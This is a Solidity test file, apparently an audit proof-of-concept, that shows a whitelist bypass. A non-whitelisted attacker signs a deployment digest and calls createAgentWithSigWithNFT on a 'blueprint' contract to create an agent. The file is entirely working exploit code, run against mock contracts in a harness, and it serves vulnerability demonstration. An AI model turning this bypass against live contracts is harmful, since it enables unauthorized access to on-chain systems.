// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L09_r1 is ExhibitHarness {
    address private attacker;
    uint256 private attackerPk;
    MockERC721 private nft;
    bytes32 private projectId;
    string private constant BASE64_PROPOSAL = "proposal";
    string private constant SERVER_URL = "url";
    address private constant PRIVATE_WORKER = address(0);
    uint256 private constant TOKEN_ID = 1;

    function _setup() private {
        attackerPk = 0xB0B;
        attacker = vm.addr(attackerPk);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, TOKEN_ID);
        projectId = keccak256(abi.encodePacked(block.timestamp, attacker));
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64_PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(attackerPk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _attacker(attacker);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker is whitelisted");
        bytes memory sig = _sign();
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)")),
            projectId,
            BASE64_PROPOSAL,
            PRIVATE_WORKER,
            SERVER_URL,
            sig,
            TOKEN_ID
        );
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "agent not created");
    }
}
